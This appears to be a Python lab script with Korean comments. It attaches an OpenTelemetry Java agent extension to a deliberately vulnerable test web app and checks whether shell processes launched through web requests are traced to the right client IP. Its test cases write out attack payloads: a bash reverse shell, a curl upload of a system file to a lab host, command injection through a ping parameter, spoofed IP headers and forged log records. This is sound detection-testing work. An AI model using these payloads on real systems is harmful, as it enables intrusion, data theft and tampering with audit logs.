"""실험 016: 웹 요청과 그 요청이 띄운 셸을 앱 안에서(OTel Java Agent 확장) 이을 수 있는지 확인하는 스크립트 (stdlib only).

사전 조건: python -I scripts/web_attacker.py up (실험 015), ./gradlew downloadAgent :agent-extension:jar

사용법
  python -I scripts/request_shell.py up      # 웹 앱에 Agent 와 확장을 붙이고, 기록을 받을 Collector 를 띄운다
  python -I scripts/request_shell.py check   # 고객 요청을 섞어서 공격하고, 찾아낸 IP 가 맞는지 확인 (약 2분)
  python -I scripts/request_shell.py cost    # Agent 를 붙인 앱과 안 붙인 앱의 메모리, 응답 시간 비교
Agent 떼기: python -I scripts/web_attacker.py up
"""
from __future__ import annotations

import io
import json
import random
import subprocess
import sys
import tarfile
import time
import uuid
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.stdout.reconfigure(encoding="utf-8")
import elastic_forward as fwd  # noqa: E402
import elastic_lab as lab  # noqa: E402
import web_attacker as web  # noqa: E402
from ebpf_lab import ROOT, SSH, VM_COMPOSE, run, ssh  # noqa: E402

AGENT, EXTENSION = ROOT / "infra/agent/opentelemetry-javaagent.jar", ROOT / "agent-extension/build/libs/agent-extension.jar"
COMPOSE = [*lab.COMPOSE, "--profile", "app-trace"]
APP_LOGS = "logs-lab.process_start.otel-*"
FAKE_IP = "203.0.113.99"  # 공격자가 헤더에 적는 가짜 IP
EXFIL, REVERSE = "be70614d-4295-473c-a953-582aef41c865", "2138bb70-5a5e-42fd-be5e-b38edf6a6777"


def up() -> None:
    if missing := [str(x.relative_to(ROOT)) for x in (AGENT, EXTENSION) if not x.exists()]:
        sys.exit(f"없는 파일: {missing}. 먼저 ./gradlew downloadAgent :agent-extension:jar 를 실행하세요")
    fwd.api_key("OTEL_ES_API_KEY", "lab-otel-gateway", [{"names": [APP_LOGS], "privileges": ["create_doc", "auto_configure"]}])
    run([*COMPOSE, "up", "-d", "otel-gateway"])
    run([*fwd.COMPOSE, "up", "-d", "--force-recreate", "forwarder"])
    fwd.install_webapp()
    web.install_nginx()
    attach_agent()
    lab.wait("앱의 프로세스 기록", 40, recorded)


def attach_agent() -> None:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as tar:
        tar.add(AGENT, "agent.jar")
        tar.add(EXTENSION, "extension.jar")
    subprocess.run([*VM_COMPOSE, "exec", "-T", "vm", *SSH, "-l", "appuser", "127.0.0.1", "sudo mkdir -p /opt/lab-web/otel && sudo tar -xf - --no-same-owner -C /opt/lab-web/otel && sudo chmod -R a+rX /opt/lab-web/otel"],
                   input=buffer.getvalue(), capture_output=True, check=True)
    ip = run(["docker", "inspect", "-f", '{{(index .NetworkSettings.Networks "otel-lab_default").IPAddress}}', run([*COMPOSE, "ps", "-q", "otel-gateway"])])
    fwd.root(f"""sed -i '/ otel-gateway$/d' /etc/hosts; echo '{ip} otel-gateway' >> /etc/hosts
mkdir -p /etc/systemd/system/lab-web-jar.service.d; cat > /etc/systemd/system/lab-web-jar.service.d/otel.conf <<'UNIT'
[Service]
Environment=OTEL_SERVICE_NAME=lab-web OTEL_EXPORTER_OTLP_ENDPOINT=http://otel-gateway:4318 OTEL_METRICS_EXPORTER=none
Environment=OTEL_JAVAAGENT_EXTENSIONS=/opt/lab-web/otel/extension.jar
# 기본값은 1초마다 모아서 보낸다. 셸이 앱을 죽이면 그 사이의 기록이 사라진다
Environment=OTEL_BLRP_SCHEDULE_DELAY=100
ExecStart=
ExecStart=/opt/lab-web/jre/bin/java -javaagent:/opt/lab-web/otel/agent.jar -Xmx128m -Dport={fwd.WEB['jar']} -jar /opt/lab-web/app.jar
Restart=always
RestartSec=1
UNIT
systemctl daemon-reload; systemctl restart lab-web-jar""")
    app_ready()


def app_ready() -> None:
    lab.wait("Agent 를 붙인 웹 앱", 60, lambda: ssh("curl -fsS 127.0.0.1/hello && echo ok", check=False) == "ok")


def recorded() -> bool:
    mark = uuid.uuid4().hex[:8]
    ssh(f"curl -fsS -d 'true {mark}' 127.0.0.1/run")
    for _ in range(10):  # PC 가 바쁘면 기록이 몇 초 늦게 들어온다
        time.sleep(1.5)
        if lab.search(APP_LOGS, [{"wildcard": {"app.child.command_line": f"*{mark}*"}}], 1):
            return True
    return False


def need_agent() -> None:
    """Agent 없이 시험하면 전부 실패로 나와서 코드가 망가진 것처럼 보인다. web_attacker.py up 이 Agent 를 뗀다."""
    if not recorded():
        sys.exit("앱이 프로세스 기록을 남기지 않음. 먼저 python -I scripts/request_shell.py up 을 실행하세요")


def check() -> int:
    need_agent()
    mark = f"app{uuid.uuid4().hex[:5]}"
    pool = random.sample([f"11.213.{a}.{b}" for a in range(1, 250) for b in range(2, 250)], 200)
    customers, spare = pool[:web.CUSTOMERS], iter(pool[web.CUSTOMERS:])
    upstream = run(["docker", "inspect", "-f", '{{(index .NetworkSettings.Networks "otel-lab_default").IPAddress}}', run([*fwd.COMPOSE, "ps", "-q", "upstream"])])

    def quote(text: str) -> str:
        return "".join(c if c.isalnum() else f"%{ord(c):02X}" for c in text)

    def post(path: str, body: str, **more) -> dict:
        return {"method": "POST", "path": path, "body": body, **more}

    def get(path: str, **more) -> dict:
        return {"method": "GET", "path": path, **more}

    # 셸이 자기 번호($APP_CHILD_ID)에 가짜 IP 를 붙인 기록. 앱이 남긴 진짜 기록과 같은 자리에 들어간다
    forged = json.dumps({"resourceLogs": [{"resource": {"attributes": [{"key": "host.name", "value": {"stringValue": "target-vm"}}]}, "scopeLogs": [{"scope": {"name": "app.process-start"}, "logRecords": [
        {"timeUnixNano": "TIME", "body": {"stringValue": "forged"}, "attributes": [{"key": "app.child.id", "value": {"stringValue": "CHILD"}}, {"key": "client.address", "value": {"stringValue": FAKE_IP}},
                                                       {"key": "app.request.id", "value": {"stringValue": "fake"}}, {"key": "app.request.ended", "value": {"boolValue": False}}]}]}]}]})
    forged = forged.replace("TIME", "'$(date +%s%N)'").replace("CHILD", "'$APP_CHILD_ID'")

    # (설명, 기대, 요청). 기대: exact = 확인된 진짜 IP 하나, none = IP 없음, unsure = IP 가 나오지만 확인 안 됨, victim = 확인된 IP 지만 속은 사람의 것
    cases = {
        **{f"post{i}": ("POST 로 명령 실행", "exact", lambda c: post("/run", c)) for i in range(8)},
        **{f"same{i}": ("10명이 동시에 POST", "exact", lambda c: post("/run", c, gap=0)) for i in range(10)},
        "get": ("주소에 명령이 있음 (GET)", "exact", lambda c: get(f"/run?{quote(c)}")),
        "inject": ("정상 기능에 명령 끼워 넣기", "exact", lambda c: get(f"/ping?host=127.0.0.1{quote(';' + c)}")),
        "raw": ("주소에 깨진 글자, 따옴표, 줄바꿈", "exact", lambda c: get(f"/run?{quote(c + ' #')}%FF%FE%22%5C%0A")),
        "hang": ("20초 동안 응답하지 않음", "exact", lambda c: post("/wait", f"{c}; sleep 20")),
        "later": ("응답하고 10초 뒤에 실행", "exact", lambda c: post("/later", c)),
        "frame": ("명령이 적힌 링크를 남이 열게 하고, 자신은 POST 로 공격", "exact", lambda c: post("/run", c, link=f"/hello?q={quote(c)}", victim=next(spare))),
        "headers": ("IP 헤더와 요청 번호를 속임", "exact", lambda c: post("/run", c, headers={"X-Real-IP": FAKE_IP, "X-Forwarded-For": FAKE_IP, "X-Request-ID": "fake"})),
        "unsampled": ("traceparent 로 trace 를 끔", "exact", lambda c: post("/run", c, headers={"traceparent": f"00-{uuid.uuid4().hex}-{uuid.uuid4().hex[:16]}-00"})),
        "pool": ("실행기(executor)에 맡겨 실행", "exact", lambda c: post("/pool", c)),
        "rev": ("리버스 셸 (셸이 띄운 bash 의 알림)", "exact", lambda c: post("/run", f"bash -c 'bash -i >& /dev/tcp/{upstream}/4444 0>&1' {c.split()[-1]}")),
        # 받는 쪽 포트는 닫혀 있다. 실제로 나가는 자료는 없다
        "exfil": ("5초 뒤 부모와 떨어져서 파일 내보내기", "exact", lambda c: post("/run", f"(setsid sh -c 'sleep 5; curl -s -m 3 -T /etc/hostname http://{upstream}:4445/{c.split()[-1]}' >/dev/null 2>&1 &)")),
        "thread": ("새 스레드(new Thread)에서 실행", "none", lambda c: post("/thread", c)),
        "queue": ("앱이 만든 큐를 거쳐 실행", "none", lambda c: post("/queue", c)),
        "lazy1": ("첫 요청이 시작한 큐: 첫 요청", "unsure", lambda c: post("/lazy-queue", c)),
        "lazy2": ("첫 요청이 시작한 큐: 다음 요청", "unsure", lambda c: post("/lazy-queue", c)),
        "relay": ("뚫린 서버 안에서 IP 를 속여 앱에 다시 요청", "exact", lambda c: post("/run", f"{c}; curl -s -H 'X-Real-IP: {FAKE_IP}' -H 'X-Request-ID: fake' -d '{c}-again' 127.0.0.1:{fwd.WEB['jar']}/run")),
        "forge": ("셸에서 가짜 기록을 수집기로 보냄", "exact", lambda c: post("/run", f"curl -s -H 'Content-Type: application/json' -d '{forged}' http://otel-gateway:4318/v1/logs; {c}")),
        "victim": ("남의 브라우저가 공격 주소를 열게 함", "victim", lambda c: get(f"/run?{quote(c)}", headers={"Sec-Fetch-Site": "cross-site"})),
        "legit": ("정상 기능을 쓴 고객", "exact", lambda c: get(f"/ping?host=127.0.0.1&{c.split()[-1]}")),
    }
    attacks = [{"key": f"{mark}-{k}", "rate": web.RATES[-1], "ip": next(spare), **make(f"echo {mark}-{k}")} for k, (_, _, make) in cases.items()]
    kill = {"key": f"{mark}-kill", "rate": 5, "ip": next(spare), **post("/run", f"kill -9 $PPID; echo {mark}-kill")}

    ssh("sudo systemctl restart lab-web-jar")  # 첫 요청이 시작하는 큐를 처음 상태로 돌린다
    app_ready()
    fwd.sync_clock()
    run([*fwd.COMPOSE, "exec", "-d", "upstream", "sh", "-c", "echo exit | timeout 90 nc -l -p 4444"])  # 리버스 셸을 받는 쪽
    start = time.time()
    traffic = web.send(customers, attacks)
    print(f"marker={mark}, 고객 요청 {traffic['customers']}건 (IP {web.CUSTOMERS}개, 실패 {traffic['error_count']}건 {traffic['errors']})", flush=True)
    web.send(customers, [kill], tail=1)
    time.sleep(16)
    got = [x for x in fwd.received(start) if x["type"] in ("alert", "web")]
    (ROOT / "build/experiments").mkdir(parents=True, exist_ok=True)
    (ROOT / "build/experiments/016.json").write_text(json.dumps({"attacks": [*attacks, kill], "traffic": traffic, "got": got}, ensure_ascii=False), encoding="utf-8")
    return judge(mark, [*attacks, kill], cases, got)


def judge(mark: str, attacks: list[dict], cases: dict, got: list[dict]) -> int:
    def outcome(needle: str, rule_id: str = fwd.JAVA) -> tuple[dict, dict] | None:
        """(명령에 needle 이 있는 첫 알림, 그 알림에 마지막으로 온 요청 정보). 명령 끝을 찾을 수 있게 빈칸을 붙여서 본다"""
        first = next((x for x in got if x["type"] == "alert" and x["rule_id"] == rule_id and needle in f"{x['command']} "), None)
        return first and (first, ([x["web"] for x in got if x["type"] == "web" and x["alert_id"] == first["id"]] or [first["web"]])[-1])

    good = True
    print("\n| 공격 | 규칙 | 찾은 방법 | 찾은 IP | 확인됨 | 예상대로 |\n|---|---|---|---|---|---|")

    def show(title: str, found: tuple[dict, dict | None] | None, ok, whose) -> None:
        nonlocal good
        if not found or not found[1]:
            print(f"| {title} | {'-' if not found else fwd.rule_name(found[0]['rule_id'])} | 알림{'은 있지만 요청 정보' if found else ''} 없음 | | | ❌ |")
            good = False
            return
        first, w = found
        good &= ok(w)
        print(f"| {title} | {fwd.rule_name(first['rule_id'])} | {w['how']} | {whose(w)} | {'예' if w['confirmed'] else '아니요'} | {'✅' if ok(w) else '❌'} |")

    by_key = {a["key"].removeprefix(f"{mark}-"): a for a in attacks}
    for k, (title, expect, _) in cases.items():
        a = by_key[k]
        if k[:4] in ("post", "same"):  # 같은 공격을 여러 번 한 것은 한 줄로
            if k.endswith("0"):
                found = [(by_key[x]["ip"], outcome(f"{mark}-{x}")) for x in cases if x[:4] == k[:4]]
                hit = sum(1 for ip, f in found if f and f[1]["confirmed"] and f[1]["ips"] == [ip])
                good &= hit == len(found)
                print(f"| {title} | {fwd.rule_name(fwd.JAVA)} | app | {len(found)}건 중 {hit}건이 공격자 | {hit}건 예 | {'✅' if hit == len(found) else '❌'} |")
            continue
        ok = {"exact": lambda w: w["confirmed"] and w["ips"] == [a["ip"]], "victim": lambda w: w["confirmed"] and w["ips"] == [a["ip"]] and w["requests"][0]["fetch_site"] == "cross-site",
              "none": lambda w: not w["ips"], "unsure": lambda w: w["how"] == "app" and not w["confirmed"] and w["ips"] == [by_key["lazy1"]["ip"]]}[expect]

        def whose(w: dict) -> str:
            if not w["ips"]:
                return "없음"
            if len(w["ips"]) > 1:
                return f"후보 {len(w['ips'])}개"
            return "고객" if k == "legit" and w["ips"] == [a["ip"]] else "속은 사람" if expect == "victim" else "공격자" if w["ips"] == [a["ip"]] else "**남의 IP**"

        rules = {"rev": [fwd.JAVA, REVERSE], "exfil": [EXFIL]}.get(k, [fwd.JAVA])
        for rule in rules:
            # 리버스 셸 알림의 명령은 'bash -i' 뿐이라 표식이 없다. 이번 시험에서 이 룰은 한 번만 울린다
            show(title, outcome("" if rule == REVERSE else f"{mark}-relay;" if k == "relay" else f"{mark}-{k}", rule), ok, whose)

    fake = lambda w: "**가짜 IP**" if w["ips"] == [FAKE_IP] else str(w["ips"])  # noqa: E731
    # 첫 셸의 명령에도 relay-again 이 있지만 뒤에 따옴표가 붙는다
    show("그렇게 해서 뜬 두 번째 셸", outcome(f"{mark}-relay-again "), lambda w: w["how"] == "app" and not w["confirmed"], fake)
    a = by_key["kill"]
    show("셸이 뜨자마자 앱을 죽임", outcome(f"{mark}-kill"), lambda w: a["ip"] in w["ips"], lambda w: "공격자" if w["ips"] == [a["ip"]] else f"후보 {len(w['ips'])}개, 공격자 {'있음' if a['ip'] in w['ips'] else '없음'}")

    delay = sorted(next((x["at"] for x in got if x.get("alert_id", x["id"]) == f["id"] and x["web"]["confirmed"]), f["at"]) - f["at"] for f in got if f["type"] == "alert" and f["web"] and f["web"]["how"] == "app")
    if delay:
        print(f"\n알림이 온 뒤 확인된 IP 가 올 때까지: 중앙 {delay[len(delay) // 2]:.1f}초, 최대 {delay[-1]:.1f}초 ({len(delay)}건)")
    blocked = sorted({x["block_ip"] for x in got if x.get("block_ip") and x["web"]})
    print("막으라고 한 IP:", blocked or "없음")
    return 0 if good and not blocked else 1


def cost() -> int:
    """같은 앱 둘을 비교한다. 8480 은 Agent 를 붙였고 8481 은 붙이지 않았다."""
    probe = """import http.client, statistics, subprocess, time
def once(c, path):
    a = time.perf_counter(); c.request("GET", path); c.getresponse().read(); return (time.perf_counter() - a) * 1000
result = {8480: {"/hello": [], "/run?true": []}, 8481: {"/hello": [], "/run?true": []}}
links = {p: http.client.HTTPConnection("127.0.0.1", p) for p in result}
for path, n in (("/hello", 3000), ("/run?true", 150)):
    for i in range(n):  # 번갈아 보내서 같은 조건으로 만든다
        for p, c in links.items():
            v = once(c, path)
            if i >= n // 5: result[p][path].append(v)
for p, unit in ((8480, "lab-web-jar"), (8481, "lab-web-loader")):
    pid = subprocess.check_output(["systemctl", "show", "-p", "MainPID", "--value", unit], text=True).strip()
    rss = next(int(x.split()[1]) // 1024 for x in open(f"/proc/{pid}/status") if x.startswith("VmRSS"))
    print("| " + ("붙임" if p == 8480 else "안 붙임") + f" | {rss}MB | " + " | ".join(f"{statistics.median(v):.2f} / {statistics.quantiles(v, n=100)[98]:.2f}ms" for v in result[p].values()) + " |")
"""
    print("| Agent | 메모리 | 평범한 요청 (중앙 / 99%) | 프로세스를 띄우는 요청 (중앙 / 99%) |\n|---|---|---|---|")
    print(fwd.root(f"python3 - <<'PY'\n{probe}\nPY"))
    return 0


if __name__ == "__main__":
    actions = {"up": up, "check": check, "cost": cost}
    if len(sys.argv) != 2 or sys.argv[1] not in actions:
        sys.exit(__doc__)
    sys.exit(actions[sys.argv[1]]())
